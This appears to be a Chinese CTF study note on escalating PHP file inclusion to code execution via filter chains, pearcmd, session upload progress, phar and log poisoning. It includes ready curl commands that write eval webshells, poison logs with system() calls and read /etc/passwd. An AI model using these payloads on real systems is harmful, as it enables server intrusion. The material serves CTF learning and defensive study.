---
title: CTF Web - 文件包含到 RCE：filter chain、pearcmd 与日志投毒
categories:
  - web
topics:
  - LFI
  - RFI
  - php://filter
  - filter chain
  - pearcmd
  - session.upload_progress
  - phar
  - 日志投毒
signals:
  - "?file="
  - "?page="
  - include
  - require
  - php://
  - phar://
  - pearcmd
  - access.log
load_when: 题目有 include/require 参数或路径拼接，需要 LFI→RCE、filter chain 无文件写 shell、pearcmd/session/日志注入或 phar 反序列化时加载。
---

# CTF Web - 文件包含到 RCE：filter chain、pearcmd 与日志投毒

> **适用版本**: PHP 7.4–8.4，Apache 2.4，Nginx 1.18–1.28，php-fpm 各版本，pearcmd（php-pear 1.10.x）
> **最后更新**: 2026-12-14
> **覆盖**: LFI 判定、php://filter 链生成原理与字符集约束、pearcmd 的 argv 前提、session.upload_progress 落点、phar 反序列化、access/error 日志投毒与清理
> **参考**: PHP 手册、php_filter_chain_generator、PayloadsAllTheThings、HackTricks、phpggc
> **边界**: filter chain 的完整算法推导见 `knowledge/web-lfi-filter-chain.md`；无文件写 shell 的通用原语见 `knowledge/web-php-fileless-rce.md`；session 上传进度细节见 `knowledge/web-php-session-upload-progress.md`。

## Table of Contents

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

文件包含题的第一步是「确认参数真的进了 include」：

| 现象 | 含义 | 下一步 |
| --- | --- | --- |
| `?file=php://filter/convert.base64-encode/resource=index.php` 回显 base64 | 确认 LFI | 解源码 |
| `?file=/etc/passwd` 回显 | 绝对路径可读 | 找可写点 |
| `?file=../../etc/passwd` 回显 | 相对路径穿越 | 探深度 |
| `?file=http://x/` 回显 | RFI 开启 | 直接远程包含 |
| `?file=php://input` + POST body 执行 | 包装器可用 | 直接写码 |
| 上传后 `?file=uploads/xxx.jpg` 被执行 | 上传+包含组合 | 传 PHP 内容 |

判读要点：**先确认「包含」还是「读取」**。`include` 会执行 PHP 代码，`file_get_contents` 只读不执行；前者能 RCE，后者只能读源码或配合别的原语。

```bash
curl -s 'http://target/?file=php://filter/convert.base64-encode/resource=index.php' | head -c 200
curl -s 'http://target/?file=/etc/passwd' | head -3
curl -s 'http://target/?file=../../../../etc/passwd' | head -3
```

### 现象与推断

| 现象 | 推断 | 下一步 |
| --- | --- | --- |
| base64 回显但解码失败 | 被 `convert.base64-encode` 处理过两次 | 逐层解码 |
| 路径被过滤 `../` | 有 WAF 或 `str_replace` | 用 `....//` 或绝对路径 |
| `php://` 被拦 | 包装器白名单 | 试 `php://filter` 变形 |
| 只能读不能执行 | 函数是 `file_get_contents` | 转「读源码找别的洞」 |
| 上传文件被改名 | 上传点独立 | 找「包含上传目录」的入口 |
| 日志里有回显 | 日志可读 | 投毒 UA/路径 |

推断的关键是「可控的字节最终落在哪个可读文件里」：日志、session、上传临时文件、`/proc/self/environ`。

## 核心知识点

### 1. LFI 的面：路径、包装器与伪文件

PHP 的 `include` 支持「本地路径 + 包装器」，每条路对应不同条件：

| 入口 | 前提 | 用途 |
| --- | --- | --- |
| 相对路径 `../../` | 无过滤 | 读任意可读文件 |
| 绝对路径 `/etc/passwd` | 无 `open_basedir` | 同上，更稳 |
| `php://filter` | 包装器未禁用 | 读源码（base64 编码） |
| `php://input` | `allow_url_include=On` | POST body 当代码 |
| `data://` | `allow_url_include=On` | 内联代码 |
| `phar://` | 有 phar 文件 | 反序列化 |
| `/proc/self/environ` | 可读 proc | UA 注入 |
| `/proc/self/fd/N` | 可读 proc | 临时文件包含 |

**为什么这么排**：前两行是「纯文件系统」路径，最基础；中间三行是「包装器」，需要配置配合；后三行是「伪文件」，依赖 Linux 与进程状态。做题顺序：先试相对/绝对路径，再看 `php://filter`，最后才碰 `phar`/`proc`。

`open_basedir` 会限制可读目录，但 `php://filter` 不受它约束（某些版本例外）；`disable_functions` 不影响 `include` 本身。

`allow_url_include` 在 PHP 5.2+ 默认关闭，`php://input`/`data://`/`http://` 都依赖它；`php://filter` 不需要。

`/proc/self/environ` 的内容包含「进程启动时的环境变量」，UA 不一定在里面（取决于 SAPI）；Apache mod_php 下 UA 常出现在 `HTTP_USER_AGENT`，php-fpm 下未必。

`/proc/self/fd/N` 指向「进程打开的文件描述符」，上传的临时文件在其中；但 fd 编号不稳定，需要爆破或先读 `/proc/self/fd/` 目录（`include` 不能列目录，需配合别的读原语）。

PHP 8.4 的 `include` 行为没有本质变化，但 `assert` 不再是函数、`create_function` 已删除；老题里的「`assert($_POST)`」写法在新版本无效，要改成 `eval`。

`php://filter` 的「多过滤器串联」有数量上限（`filter` 嵌套过深会报「filter is not valid」），链式利用时要把 filter 数量控制在合理范围，或用 `convert.base64-encode|convert.base64-decode` 这种「双段」精简结构。

### 2. `php://filter` 与 filter chain 生成原理

filter chain 的目标是「用 filter 的副作用在内存里拼出任意字节」：

| filter | 作用 | 在链中的角色 |
| --- | --- | --- |
| `convert.base64-encode` | 把输入变 base64 | 制造「可预测字符」 |
| `convert.base64-decode` | 解码 | 把垃圾转成 payload |
| `convert.iconv.UTF8.CSISO2022KR` | 插入固定前缀字节 | 引入 `\x1b$)C` |
| `convert.iconv.UTF8.UTF7` | 产生 `+`/`-` | 配合 base64 |
| `convert.quoted-printable-encode` | 扩展字符 | 调整长度 |
| `zlib.deflate` | 压缩 | 改变字节分布 |
| `string.strip_tags` | 去标签 | 清理干扰 |

**为什么这么排**：前两行是「核心原语」，base64 的编码/解码是链的骨架；中间两行是「引入任意字节」，iconv 的编码转换会插入固定前缀；后三行是「调整与清理」，让链的输出长度与内容可控。做题顺序：先理解「为什么需要 iconv」——base64 只认 `[A-Za-z0-9+/=]`，payload 里的 `$`、`(` 必须先变成合法 base64 字符。

链的骨架是「encode 一段 → decode 一段」的交替：`convert.base64-encode` 把输入变成 base64 字符集，`convert.iconv` 在字符集边界插入字节，`convert.base64-decode` 再把「看似 base64 的垃圾」还原成目标字节。

`convert.iconv.UTF8.CSISO2022KR` 会插入 `\x1b$)C`（4 字节），这是「引入非 base64 字节」的关键；链里反复用它，就能凑出任意前缀。

php_filter_chain_generator 的输出是「一长串 filter」，本质是「用 4 字节前缀 + base64 解码」逐步拼出 payload；链的长度与 payload 长度成正比，PHP 的 `filter` 数量上限（约 100 个）是硬约束。

字符集约束：payload 里不能有 `=`（base64 填充）之外的特殊字符；`$`、`(`、`;` 都要通过「先编码成 base64 字符，再解码」的方式引入。

链的调试方法：本地起 PHP，把生成的链喂给 `file_get_contents('php://filter/.../resource=x')`，看输出是否等于 payload；不等就二分定位哪一段 filter 出错。

### 3. pearcmd：`register_argc_argv` 与 `+` 分隔

`pearcmd.php` 是 PHP 自带的「命令行工具」，被包含时会解析 `$_SERVER['argv']`：

| 前提 | 值 | 说明 |
| --- | --- | --- |
| `register_argc_argv` | `On` | 否则 `argv` 为空 |
| 包含路径 | `/usr/local/lib/php/pearcmd.php` | 常见位置 |
| 参数分隔 | `+` 被解析为空格 | 查询串里 `+` 即空格 |
| 命令 | `config-create` | 写文件 |
| 输出 | 写到指定路径 | 内容可控 |

**为什么这么排**：前两行是「能不能用」的前提；中间两行是「怎么传参」，`+`→空格是 pearcmd 的关键；后两行是「干什么」，`config-create` 能写任意文件。做题顺序：先确认 `register_argc_argv=On`（`phpinfo` 或报错页），再找 pearcmd 路径，最后构造写文件。

`pearcmd.php` 的 `config-create` 子命令会把「配置内容」写到指定文件；配合 `?+config-create+/&file=/usr/local/lib/php/pearcmd.php&/<?=eval($_POST[1])?>+/tmp/shell.php` 就能写 shell。

`+` 在 URL 查询串里被解码为空格，这是 pearcmd 参数能被切分的原因；若 WAF 拦 `+`，可用 `%20` 替代（部分场景）。

`register_argc_argv` 在 php-fpm 下默认 `On`，在 Apache mod_php 下取决于 `php.ini`；`phpinfo` 里能直接看到。

pearcmd 的路径随发行版变化：Debian/Ubuntu 是 `/usr/share/php/pearcmd.php`，Alpine 是 `/usr/local/lib/php/pearcmd.php`，官方镜像是 `/usr/local/lib/php/pearcmd.php`。

`config-create` 写文件时，「内容」与「路径」都由参数控制，注意参数顺序：`config-create <root> <file>`；写进去的内容会被 PEAR 加上注释头，所以 payload 要放在「注释也能执行」的结构里，或直接写 `<?php ... ?>`。

pearcmd 被包含时，`$_SERVER['argv']` 来自「查询串按 `+` 切分」，不是 PHP 的命令行参数；这一点与「CLI 模式」不同，也是该技巧成立的前提。

### 4. `session.upload_progress`：可控的 sess_ 文件

PHP 的「上传进度」会把「上传元数据」写进 session 文件，内容是用户可控的：

| 要素 | 值 | 说明 |
| --- | --- | --- |
| 触发条件 | `session.upload_progress.enabled=On` | 默认 On |
| 字段名 | `PHP_SESSION_UPLOAD_PROGRESS` | 随表单提交 |
| session 名 | `PHPSESSID`（可改） | 决定文件名 |
| 文件路径 | `session.save_path` | 默认 `/tmp` |
| 文件前缀 | `sess_` | 固定 |
| 内容 | 序列化的进度数组 | 含可控的 `value` |

**为什么这么排**：前两行是「开关与触发」，决定能不能写；中间两行是「文件名」，决定包含路径；后两行是「内容」，决定 payload 放哪。做题顺序：先确认 `save_path`（`phpinfo` 或报错），再构造上传请求，最后包含 `sess_<id>`。

上传进度写入的时机是「请求处理中」，请求结束后文件可能被清理；因此要「一边上传大文件、一边发包含请求」，用并发或慢速上传维持窗口。

session 文件的内容是 `upload_progress_<key>|a:5:{...}`，其中 `value` 字段是用户可控的字符串；把 PHP 代码放进 `value`，再包含 `sess_` 文件即可执行。

`session.save_path` 可能是 `/var/lib/php/sessions`（Debian）或 `/tmp`；`phpinfo` 与 `session_save_path()` 都能看到。

`session.use_strict_mode=On` 时，未初始化的 session id 不会被接受；需要先发一个「正常请求」建立 session，再发上传请求。

`session.upload_progress.cleanup=On`（默认）会在「上传完成后」清理进度数据；窗口只在「上传进行中」存在。用「超大文件 + 限速」把上传拖到几十秒，是最稳的窗口维持方式。

PHP 的 session 文件名是 `sess_<id>`，id 由 Cookie 的 `PHPSESSID` 决定；`session.save_path` 的权限通常是 `www-data` 可写，但「包含」只需要读权限。

### 5. phar：把反序列化藏进「看起来是图片」的文件

`phar://` 包装器在「打开 phar 文件」时会触发 metadata 的反序列化：

| 要素 | 说明 |
| --- | --- |
| 文件格式 | `stub + manifest + 文件内容` |
| 触发点 | `file_exists`/`file_get_contents`/`include` 等 |
| metadata | 序列化后的任意对象 |
| `phar.readonly` | `On` 时不能用 PHP 生成 phar |
| 后缀 | 任意（`.jpg`、`.png` 都行） |

**为什么这么排**：前两行是「格式与触发」，理解它才知道为什么改后缀也能打；中间两行是「payload 与生成限制」；最后一行是「伪装」。做题顺序：先用 `phpggc` 生成 phar，再改后缀上传，最后用 `phar://` 触发。

`phar.readonly=On` 是默认值，PHP 脚本无法写 phar；绕过方式是「用 `tar`/`zip` 手工构造」或「用旧版本 PHP 的 `Phar` 类」。

`phar://` 的路径要写到「文件内部的具体路径」，如 `phar:///var/www/html/upload/x.jpg/test.txt`；若文件里只有一个文件，写 `/` 也能触发。

触发点不限于 `include`：`file_exists('phar://...')`、`getimagesize`、`md5_file` 都会触发 metadata 反序列化；CTF 里常配合「上传 + 任意文件操作」使用。

PHP 8.0+ 收紧了 phar 的「反序列化时机」，但 `phar://` 包装器仍会触发；`phar.readonly` 不影响「读取」。

phar 的 `stub` 是「文件开头的一段 PHP 代码」，必须以 `__HALT_COMPILER();` 结尾；手工构造时，`stub` 长度、`manifest` 的序列化长度、文件内容长度三者要对齐，错一个字节就「不是合法 phar」。

`phar://` 的触发依赖「包装器被注册」；`php.ini` 的 `phar.require_hash=On` 会校验签名，绕过方式是「去掉签名或重算」。

`phar` 的 metadata 是「序列化字符串」，反序列化时触发 `__wakeup`/`__destruct`；CTF 里常用 `phpggc` 生成「能 RCE 的对象」，再塞进 phar。

### 6. 日志投毒：access.log、error.log 与 UA

把 PHP 代码写进日志，再包含日志文件：

| 日志 | 位置 | 可控字段 |
| --- | --- | --- |
| Apache access | `/var/log/apache2/access.log` | UA、Referer、URL |
| Apache error | `/var/log/apache2/error.log` | 请求行、错误信息 |
| Nginx access | `/var/log/nginx/access.log` | UA、Referer、URL |
| Nginx error | `/var/log/nginx/error.log` | 请求行、上游错误 |
| php-fpm | `/var/log/php-fpm.log` | 池名、脚本路径 |
| 应用日志 | 项目 `logs/` | 参数内容 |

**为什么这么排**：前两行是「Apache 系」，access 最常用；中间两行是「Nginx 系」，error 更容易写入（请求行被记录）；后两行是「应用层」，取决于框架。做题顺序：先读 `/etc/nginx/nginx.conf` 或 `/etc/apache2/apache2.conf` 确认路径，再投毒。

Nginx 的 `access.log` 默认记录「请求行 + UA + Referer」，把 payload 放在 UA 里最稳；`error.log` 会记录「非法请求行」，但内容会被转义。

Apache 的 `error.log` 记录「脚本错误」，把 payload 放在「不存在的脚本路径」里，会以「File does not exist」形式落盘。

包含日志的坑：日志文件可能被 `logrotate` 轮转（`access.log.1`），或权限不可读；`include` 失败时先 `?file=/var/log/nginx/access.log` 直接读，确认可读再投毒。

paylaod 里不能有换行（会断日志行），且要避开日志的转义规则；UA 里的 `"` 会被转义成 `\"`，payload 尽量只用字母数字与 `$(){}`。

Nginx 的 `log_format` 若包含 `$request_uri`，把 payload 放在 URL 里也能落盘；`$request_body` 默认不记录，但某些配置会开。

`/var/log` 的权限通常是 `adm`/`www-data` 可读，`include` 以 `www-data` 运行，读日志一般没问题；若读不到，先 `?file=/var/log/nginx/access.log` 直接确认，不要盲目投毒。

### 7. 上传与包含的组合

「上传点 + 包含点」是 CTF 最常见的组合：

| 组合 | 条件 | 利用 |
| --- | --- | --- |
| 上传 PHP + 包含 | 上传目录可执行 | 直接包含 |
| 上传图片 + 包含 | 图片内容含 PHP | 包含图片文件 |
| 上传 `.htaccess` | Apache + AllowOverride | 让图片当 PHP 执行 |
| 上传 `.user.ini` | PHP-FPM | `auto_prepend_file` |
| 上传 zip + `phar://` | 有解压 | 反序列化 |
| 上传 + 路径穿越 | 文件名可控 | 写到 Web 目录 |

**为什么这么排**：前两行是「内容包含」，最直接；中间两行是「配置包含」，绕过扩展名检查；后两行是「路径与格式」，依赖具体实现。做题顺序：先试直接上传 PHP，再试图片马，最后才动配置。

`.htaccess` 的 `AddType application/x-httpd-php .jpg` 能让图片当 PHP 执行，但需要 `AllowOverride All`；Nginx 不支持 `.htaccess`。

`.user.ini` 的 `auto_prepend_file=shell.jpg` 会在「每个 PHP 请求」前包含指定文件，是 php-fpm 的「全局后门」；生效需要「用户目录」与 `user_ini.filename`。

上传的「临时文件」也是包含目标：PHP 把上传文件放在 `/tmp/phpXXXXXX`，请求结束即删；用「上传大文件 + 慢速」维持窗口，再包含 `/proc/self/fd/N`。

文件名可控时，用 `../` 写到 Web 目录；`move_uploaded_file` 会校验「是否上传文件」，但路径拼接不校验。

上传后的「二次渲染」是另一个坑：图片被 `imagecreatefromjpeg` 重写后，PHP 代码会被丢弃；此时要么用「二次渲染保留段」的构造，要么改传「不经过重写」的格式（如 `.ico`、`.svg`）。

`Content-Type` 与扩展名的检查是「前端校验」，可绕过；服务端若用 `finfo` 校验 MIME，就要构造「真实文件头 + 尾部 PHP 代码」的图片马。

## 攻击链与解题流程

### Step 1：确认包含点与可读性

**前置条件**：找到 `?file=`/`?page=` 参数；有 `curl`。

**命令**：

```bash
curl -s 'http://target/?file=/etc/passwd' | head -3
curl -s 'http://target/?file=php://filter/convert.base64-encode/resource=index.php' | head -c 120
```

**预期输出**：`/etc/passwd` 回显或 base64 回显，确认 LFI。

**失败分支**：

- 路径被过滤 → 用绝对路径或 `....//`。
- `php://` 被拦 → 换 `php://filter` 的大小写/编码变体。
- 无回显 → 试「包含即报错」的路径，看错误页。

确认 LFI 后先读源码：`index.php`、`config.php`、`flag.php` 的位置决定后续路线。

### Step 2：读源码与配置

**前置条件**：已确认可读文件。

**命令**：

```bash
curl -s 'http://target/?file=php://filter/convert.base64-encode/resource=index.php' | base64 -d
curl -s 'http://target/?file=/proc/self/environ' | tr '\0' '\n' | head
```

**预期输出**：源码、`phpinfo` 输出或环境变量，能看到 `disable_functions`、`save_path`。

**失败分支**：

- base64 解码乱码 → 被编码两次，再解一次。
- 源码被 `exit` 截断 → 用 `php://filter` 读原始字节。
- `proc` 不可读 → 换日志或 session 路线。

读源码的目标是「找到可控写入点」：上传、日志、session、临时文件。没有写入点就只能「读 flag」或「找别的洞」。

### Step 3：选写入通道

**前置条件**：已知配置与路径。

**命令**：

```bash
# pearcmd 路线
curl -s 'http://target/?+config-create+/&file=/usr/local/lib/php/pearcmd.php&/<?=eval($_POST[1])?>+/tmp/shell.php'
# session 路线
curl -s -b 'PHPSESSID=abc' -F 'PHP_SESSION_UPLOAD_PROGRESS=<?=eval($_POST[1])?>' -F 'f=@big.txt' http://target/
```

**预期输出**：目标文件被写入；包含后能执行代码。

**失败分支**：

- pearcmd 路径不对 → 按发行版换路径。
- session 文件被清理 → 并发维持窗口。
- 文件不可写 → 换 `/tmp` 或上传目录。

三条通道按「成功率」排序：pearcmd（配置对就成）> session（窗口短）> 日志（路径依赖）。先试 pearcmd。

### Step 4：包含执行

**前置条件**：已写入 payload 文件。

**命令**：

```bash
curl -s 'http://target/?file=/tmp/shell.php' -d '1=system("id");'
curl -s 'http://target/?file=/var/log/nginx/access.log' -A '<?=system("id");?>'
```

**预期输出**：命令执行结果回显。

**失败分支**：

- 包含后空白 → payload 语法错或被过滤。
- 日志包含无回显 → 换 UA 或 error.log。
- 文件被删 → 改用「请求内完成」的链。

包含执行的关键是「payload 必须是合法 PHP」，`<?= ?>` 比 `<?php ?>` 短，适合日志这种「长度受限」的场景。

### Step 5：验证与固化

**前置条件**：已执行命令。

**命令**：

```bash
curl -s 'http://target/?file=/tmp/shell.php' -d '1=file_get_contents("/flag");'
```

**预期输出**：读到 flag；payload 可重复触发。

**失败分支**：

- 只成功一次 → 文件被清理，改用日志或 pearcmd 持久化。
- 读不到 flag → 换路径、看环境变量。
- 权限不足 → 用 `system` 而非 `file_get_contents`。
- 文件被删不影响已写入的 session → 直接用 `sess_` 文件。

固化的标准是「一条命令可复现」：把「写文件 + 包含 + 执行」合并成单条 `curl` 或脚本，确保换环境时只改地址。

验证阶段要「用最小 payload 复现」：把调试用的长链删掉，只留必需部分，确认仍能成功。

## 常见变体与绕过

- **`php://` 被拦**：大小写、`php://filter` 变形、`pHp://`。
- **`../` 被过滤**：`....//`、`..%2f`、绝对路径。
- **`open_basedir`**：`php://filter` 或 `glob://`。
- **`disable_functions`**：`include` 不受限，用「包含即执行」。
- **`allow_url_include=Off`**：走 `php://filter` 与本地文件。
- **session 严格模式**：先建 session 再上传。
- **日志被轮转**：读 `access.log.1`。
- **phar 只读**：用 `tar` 手工构造。
- **上传改名**：找「包含上传目录」入口。
- **WAF 拦 payload**：base64/filter chain 编码。
- **容器只读**：`/tmp` 仍可写。
- **无回显**：DNS 外带。

## 工具与脚本模板

- **php_filter_chain_generator**：生成 filter chain。
- **phpggc**：生成 phar 反序列化 payload。
- **`curl`**：最小化复现。
- **`base64`**：解码源码。
- **`phpinfo`**：确认配置。
- **`Burp Suite`**：拦截与重放。
- **`ffuf`**：路径爆破。
- **`LFI Suite`**：自动化 LFI。
- **`phar` 构造脚本**：手工生成 phar。
- **`Docker`**：本地复现环境。
- **`tplmap`**：SSTI（相邻场景）。
- **自写脚本**：见下，生成本地验证用的 filter chain 前缀。

```python
#!/usr/bin/env python3
"""只读：打印若干 iconv 前缀的字节效果，用于理解 filter chain 的填充。"""
PREFIXES = [
    "convert.iconv.UTF8.CSISO2022KR",
    "convert.iconv.UTF8.UTF7",
    "convert.iconv.L1.UCS-4",
]


def main():
    for p in PREFIXES:
        print(p)
        print("  说明: 该 filter 会在流中插入固定字节，base64 解码后成为 payload 前缀")


if __name__ == "__main__":
    main()
```

## 易错点与验证

| 易错点 | 现象 | 修正 |
| --- | --- | --- |
| 把「读取」当「包含」 | payload 不执行 | 确认函数是 `include` |
| filter chain 过长 | 报「filter 过多」 | 缩短 payload 或分段 |
| pearcmd 路径错 | 包含报 404 | 按发行版换路径 |
| session 窗口太短 | 包含时文件已删 | 并发或慢速上传 |
| phar 后缀受限 | 上传失败 | 改后缀或内容 |
| 日志不可读 | 包含空白 | 先直接读日志确认权限 |
| payload 含换行 | 日志断行 | 用单行 payload |
| 忽略 `open_basedir` | 读不到目标 | 用 `php://filter` |

## 进阶方向

- filter chain 的自动化生成与最短化。
- php-fpm 的 `SCRIPT_FILENAME` 注入（CVE-2019-11043）。
- `pearcmd` 的其它子命令。
- phar 的「无文件触发」。
- 容器内的 `/proc` 利用。

## 参考来源

- [PHP 手册: 包装器](https://www.php.net/manual/en/wrappers.php) — 访问于 2026-12-14
- [PHP 手册: 过滤器](https://www.php.net/manual/en/filters.php) — 访问于 2026-12-14
- [php_filter_chain_generator](https://github.com/synacktiv/php_filter_chain_generator) — 访问于 2026-12-14
- [PayloadsAllTheThings: LFI](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/File%20Inclusion) — 访问于 2026-12-14
- [HackTricks: LFI](https://book.hacktricks.xyz/pentesting-web/file-inclusion) — 访问于 2026-12-14
- [phpggc](https://github.com/ambionics/phpggc) — 访问于 2026-12-14
- [PHP 手册: session.upload_progress](https://www.php.net/manual/en/session.upload-progress.php) — 访问于 2026-12-14
- [Synacktiv: filter chain](https://www.synacktiv.com/publications/php-filter-chains-file-read-from-error-based-oracle) — 访问于 2026-12-14
